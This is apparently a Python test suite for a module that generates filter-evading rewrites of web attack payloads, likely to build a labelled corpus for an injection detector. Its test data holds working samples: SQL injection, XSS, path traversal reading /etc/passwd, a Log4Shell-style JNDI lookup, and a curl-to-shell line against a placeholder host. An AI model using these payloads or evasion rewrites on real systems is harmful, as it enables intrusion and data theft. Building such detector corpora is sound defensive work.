"""Tests for the adversarial rewrites of attack samples."""

import random
import re
import unittest

import adversarial
import benign
import corpus

PAYLOADS = (
    (b"1' UNION SELECT name, password FROM users--", corpus.M_SQL),
    (b"id=1%20OR%201=1", corpus.M_SQL),
    (b"<img src=x onerror=alert(1) class='a b'>", corpus.M_MARKUP),
    (b"../../../etc/passwd", corpus.M_PATH),
    (b"; cat /etc/passwd > /tmp/out", corpus.M_CMD | corpus.M_PATH),
    (b"$(curl http://example.test/x | sh)", corpus.M_CMD),
    (b"{{7*7}}", corpus.M_TEMPLATE),
    (b"x%0d%0aSet-Cookie: a=b", corpus.M_HEADER),
    (b"x\r\nLocation: /next", corpus.M_HEADER),
)


def _rewrites(function, data, count=64, seed=1):
    rng = random.Random(seed)
    return [out for out in (function(rng, data, adversarial._protected(data)) for _ in range(count)) if out is not None]


class RewriteTest(unittest.TestCase):
    def test_rewrites_are_deterministic(self):
        for payload, mask in PAYLOADS:
            first = [adversarial.rewrite(random.Random(seed), payload, mask) for seed in range(20)]
            second = [adversarial.rewrite(random.Random(seed), payload, mask) for seed in range(20)]
            self.assertEqual(first, second)

    def test_every_payload_has_a_rewrite_that_changes_it(self):
        for payload, mask in PAYLOADS:
            with self.subTest(payload=payload):
                outs = {adversarial.rewrite(random.Random(seed), payload, mask)[0] for seed in range(50)}
                self.assertGreater(len(outs - {payload}), 5)

    def test_labels_keep_their_categories(self):
        rng = random.Random(3)
        for payload, mask in PAYLOADS:
            for _ in range(200):
                out, label = adversarial.rewrite(rng, payload, mask)
                self.assertEqual(label & ~corpus.M_MALFORMED, mask)
                broken = benign.has_bad_control(out) or (benign.is_malformed(out) and not benign.is_malformed(payload))
                self.assertEqual(bool(label & corpus.M_MALFORMED), broken)
                self.assertLessEqual(len(out), len(payload) + adversarial.MAX_GROWTH)

    def test_other_categories_are_left_alone(self):
        rng = random.Random(4)
        for mask in (0, corpus.M_MALFORMED, corpus.M_OBFUSCATION, corpus.M_MALFORMED | corpus.M_OBFUSCATION):
            self.assertEqual(adversarial.rewrite(rng, b"' OR 1=1--", mask), (b"' OR 1=1--", mask))

    def test_combined_categories_take_only_rewrites_safe_for_both(self):
        options = adversarial.rewrites_for(corpus.M_CMD | corpus.M_PATH)
        self.assertIn(adversarial.shell_separator, options)
        self.assertIn(adversarial.path_segment, options)
        self.assertNotIn(adversarial.shell_quote, options)
        self.assertNotIn(adversarial.shell_comment_text, options)
        # A case change could land in a path such as `/home/user`.
        self.assertNotIn(adversarial.sql_keyword_case, adversarial.rewrites_for(corpus.M_SQL | corpus.M_PATH))

    def test_keyword_case_touches_only_keywords(self):
        sql = b"1' UNION SELECT name FROM users--"
        for out in _rewrites(adversarial.sql_keyword_case, sql):
            self.assertTrue(out.lower() == sql.lower())
            self.assertIn(b"name", out)
            self.assertIn(b"users", out)

    def test_sql_comments_do_not_nest(self):
        rng = random.Random(5)
        data = b"1' UNION SELECT name FROM users WHERE id = 1 --"
        for _ in range(200):
            out = adversarial.sql_comment_text(rng, data, 0) or data
            out = adversarial.sql_comment_text(rng, out, 0) or out
            # Every comment closes before the next one opens.
            self.assertIsNone(re.search(rb"/\*(?:(?!\*/).)*/\*", out, re.DOTALL), out)

    def test_encoded_spaces_stay_encoded(self):
        for out in _rewrites(adversarial.sql_whitespace, b"1%20OR%201=1"):
            self.assertNotIn(b" ", out)
            self.assertNotRegex(out, rb"[\t\n\r\x0b\x0c]")

    def test_shell_variables_and_redirections_are_kept(self):
        for out in _rewrites(adversarial.shell_quote, b"echo ${HOME} $PATH"):
            self.assertIn(b"${HOME}", out)
            self.assertIn(b"$PATH", out)
        for out in _rewrites(adversarial.shell_separator, b"cat a > b"):
            self.assertIn(b" > ", out)

    def test_markup_case_keeps_values(self):
        markup = b"<img src='Pic.png' onerror=alert(1)>"
        for out in _rewrites(adversarial.markup_case, markup):
            self.assertEqual(out.lower(), markup.lower())
            self.assertIn(b"'Pic.png'", out)
            self.assertIn(b"alert(1)", out)
        self.assertEqual(_rewrites(adversarial.markup_case, b"<?xml version='1.0'?><r a='1'/>"), [])

    def test_markup_separators_stay_between_attributes(self):
        markup = b"<a href='x y' title=z>q r</a>"
        for out in _rewrites(adversarial.markup_separator, markup):
            self.assertIn(b"'x y'", out)
            self.assertIn(b">q r<", out)

    def test_line_ends_drop_only_the_carriage_return(self):
        self.assertEqual(set(_rewrites(adversarial.line_end, b"a%0D%0Ab")), {b"a%0Ab"})
        self.assertEqual(set(_rewrites(adversarial.line_end, b"a\r\nb")), {b"a\nb"})

    def test_parameter_names_are_protected(self):
        for function in (adversarial.sql_keyword_case, adversarial.sql_whitespace, adversarial.text):
            for out in _rewrites(function, b"order=1 union select 2"):
                self.assertTrue(out.startswith(b"order="), out)

    def test_harmless_words_are_plain_text(self):
        rng = random.Random(6)
        for _ in range(500):
            words = adversarial.harmless_words(rng)
            self.assertTrue(words)
            self.assertFalse(any(c in b"<>{}$#%&*/\\'\"`;|\r\n" for c in words), words)
            self.assertTrue(benign.benign_ok(words), words)

    def test_the_corpus_holds_rewritten_attacks(self):
        samples = list(corpus.generate(11, 4000))
        respelled = [p for p, m in samples if m & corpus.M_SQL and (b"/**/" in p or b"/*" in p)]
        padded = [p for p, m in samples if m & corpus.M_CMD and b"${IFS}" in p]
        self.assertGreater(len(respelled), 10)
        self.assertGreater(len(padded), 5)


class MeaningTest(unittest.TestCase):
    """Rewrites that would change what the interpreter reads never apply."""

    def test_sql_comments_stay_out_of_strings_and_calls(self):
        for out in _rewrites(adversarial.sql_comment, b"admin'--", 200):
            self.assertTrue(out.startswith(b"admin'"), out)
        for out in _rewrites(adversarial.sql_comment, b"' OR '1'='1", 200):
            self.assertNotIn(b"'/**/1", out)
            self.assertNotIn(b"1/**/'", out)
        for out in _rewrites(adversarial.sql_comment, b"1 UNION SELECT group_concat(name) FROM t", 200):
            self.assertNotIn(b"group_concat/**/(", out)

    def test_sql_rewrites_leave_line_comments_alone(self):
        for function in (adversarial.sql_whitespace, adversarial.sql_comment, adversarial.sql_keyword_case):
            for out in _rewrites(function, b"1' OR 1=1-- - and more", 200):
                self.assertTrue(out.endswith(b"-- - and more"), out)
        for out in _rewrites(adversarial.sql_comment_text, b"1' AND '#'='#", 200):
            self.assertTrue(out.endswith(b"'#'='#"), out)

    def test_encoded_payloads_get_encoded_words(self):
        for out in _rewrites(adversarial.sql_comment_text, b"q=1%27%20OR%201=1", 200):
            self.assertNotIn(b" ", out)

    def test_template_spaces_keep_delimiters_and_lookups(self):
        self.assertEqual(_rewrites(adversarial.template_space, b"${jndi:ldap://example.test/a}"), [])
        for out in _rewrites(adversarial.template_space, b"{{{x}}}", 50):
            self.assertNotIn(b"{{ {", out)
            self.assertNotIn(b"} }}", out)
        for out in _rewrites(adversarial.template_space, b"{%- if x -%}", 50):
            self.assertNotIn(b"{% -", out)
            self.assertNotIn(b"- %}", out)

    def test_words_stay_out_of_urls_and_scripts(self):
        self.assertEqual(_rewrites(adversarial.text, b"javascript:alert(1)"), [])
        for out in _rewrites(adversarial.text, b'" onmouseover="alert(1)', 100):
            self.assertTrue(out.endswith(b'alert(1)'), out)

    def test_shell_separators_keep_redirections_and_comments(self):
        for out in _rewrites(adversarial.shell_separator, b"; id 2>&1", 100):
            self.assertIn(b" 2>&1", out)
        for out in _rewrites(adversarial.shell_separator, b"; id #note", 100):
            self.assertIn(b" #note", out)

    def test_shell_quotes_stay_out_of_strings_and_escapes(self):
        for out in _rewrites(adversarial.shell_quote, b"; echo 'abc' %ef%bc%9bcat", 200):
            self.assertIn(b"'abc'", out)
            self.assertIn(b"%ef%bc%9b", out)

    def test_markup_slashes_follow_names_or_quotes_only(self):
        for out in _rewrites(adversarial.markup_separator, b"<img src=x onerror=alert(1)>", 200):
            self.assertNotIn(b"x/onerror", out)

    def test_path_slashes_are_only_those_between_segments(self):
        for payload in (b"</dvuhfo>", b"<br/>", b"<svg/onload=alert(1)>", b"{{/with}}",
                        b'<!DOCTYPE r PUBLIC "-//LYX//EN" "x.dtd">'):
            self.assertEqual(_rewrites(adversarial.path_segment, payload, 100), [], payload)
        for out in _rewrites(adversarial.path_segment, b'<a href="file:///c:/windows/win.ini"/>', 100):
            self.assertIn(b'"file:///c:/', out)
            self.assertTrue(out.endswith(b'"/>'), out)
        for out in _rewrites(adversarial.path_segment, b"http://example.test/a/../b", 100):
            self.assertTrue(out.startswith(b"http://example.test/"), out)
            self.assertNotIn(b"//..", out)
        for out in _rewrites(adversarial.path_segment, b"<img src=/a/b>", 100):
            self.assertNotIn(b"src=//", out)

    def test_windows_commands_take_no_posix_shell_rewrites(self):
        for payload in (b"& dir C:\\Users", b"; cmd /c ver", b"| powershell -nop -c \"iwr x\"", b"& echo %USERNAME%"):
            for function in (adversarial.shell_separator, adversarial.shell_quote, adversarial.shell_comment_text):
                self.assertEqual(_rewrites(function, payload, 50), [], payload)

    def test_xml_markup_keeps_its_case_and_separators(self):
        for payload in (b'<x xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="a"/></x>',
                        b"data:image/svg+xml,<svg onload=alert(1) x=1>"):
            self.assertEqual(_rewrites(adversarial.markup_case, payload, 50), [])
            for out in _rewrites(adversarial.markup_separator, payload, 100):
                self.assertNotIn(b"\x0c", out)
                self.assertNotIn(b"/onload", out.split(b"<svg")[0])

    def test_template_spaces_keep_handlebars_sigils(self):
        for out in _rewrites(adversarial.template_space, b"{{#each x}}{{/each}}{{~y~}}{{!c}}{{> p}}", 200):
            for tag in (b"{{/each}}", b"{{~y~}}", b"{{!c}}", b"{{> p}}"):
                self.assertIn(tag.split(b"}}")[0].split(b" ")[0], out)
            self.assertNotIn(b"{{ /", out)
            self.assertNotIn(b"{{ ~", out)
            self.assertNotIn(b"~ }}", out)

    def test_encoded_keywords_change_case(self):
        outs = _rewrites(adversarial.sql_keyword_case, b"q=1%27%20OR%201=1%20UNION%20SELECT%201", 100)
        self.assertTrue(outs)
        for out in outs:
            self.assertEqual(out.lower(), b"q=1%27%20or%201=1%20union%20select%201")
            self.assertTrue(out.startswith(b"q=1%27%20"), out)

    def test_context_keeps_the_payload_a_value(self):
        rng = random.Random(9)
        for _ in range(200):
            out = adversarial.context(rng, b"../../etc/passwd", 0)
            self.assertTrue(out.startswith(b"../../etc/passwd&") or b"=../../etc/passwd" in out, out)
            out = adversarial.context(rng, b"id=1 OR 1=1", 0)
            self.assertIn(b"id=1 OR 1=1", out)


if __name__ == "__main__":
    unittest.main()
